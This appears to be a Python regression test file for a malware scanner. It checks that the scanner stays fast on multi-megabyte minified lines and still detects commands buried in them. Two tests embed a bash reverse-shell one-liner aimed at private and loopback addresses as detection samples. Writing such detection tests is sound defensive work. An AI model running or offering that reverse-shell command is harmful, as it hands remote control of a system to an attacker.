"""The static scanner must stay fast on pathological input and keep detecting.

Regression: shlex.split is O(n²) in token length, and the scanner used to tokenize
whole lines. A single multi-MB minified line (a bundled .js run by node) pinned a CPU
for over an hour, hanging the Protect daemon (and, in scan-watch --block, every open
of a watched file).
"""

from __future__ import annotations

import time

from aegisx_api.detection.defaults import create_default_engine
from aegisx_api.operator.scan import scan_bytes

ENGINE = create_default_engine()


def test_multi_megabyte_single_line_scans_quickly() -> None:
    data = b'var a="' + b"x" * (2 * 1024 * 1024) + b'";\n'
    started = time.monotonic()
    report = scan_bytes(data, "/home/u/app/bundle.js", engine=ENGINE)
    assert time.monotonic() - started < 10
    assert report.hits == []


def test_many_short_statements_on_one_line_are_bounded() -> None:
    data = b"#!/usr/bin/env node\n" + b"f(1);" * 400_000 + b"\n"
    started = time.monotonic()
    scan_bytes(data, "/home/u/app/min.js", engine=ENGINE)
    assert time.monotonic() - started < 30


def test_command_buried_in_long_minified_line_is_still_found() -> None:
    filler = b"var q=1;" * 2000  # pushes the payload far past the first 4096 chars
    data = filler + b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1;" + filler + b"\n"
    report = scan_bytes(data, "/home/u/x.js", engine=ENGINE)
    assert report.score >= 90, [h.rule_id for h in report.hits]


def test_repeated_lines_neither_cost_time_nor_use_up_the_budget() -> None:
    script = "x=1; ls /a/b/c\n" * 8000 + "bash -i >& /dev/tcp/127.0.0.1/9 0>&1\n"
    started = time.monotonic()
    report = scan_bytes(script.encode(), "padded.sh")
    assert report.score >= 90
    assert time.monotonic() - started < 1
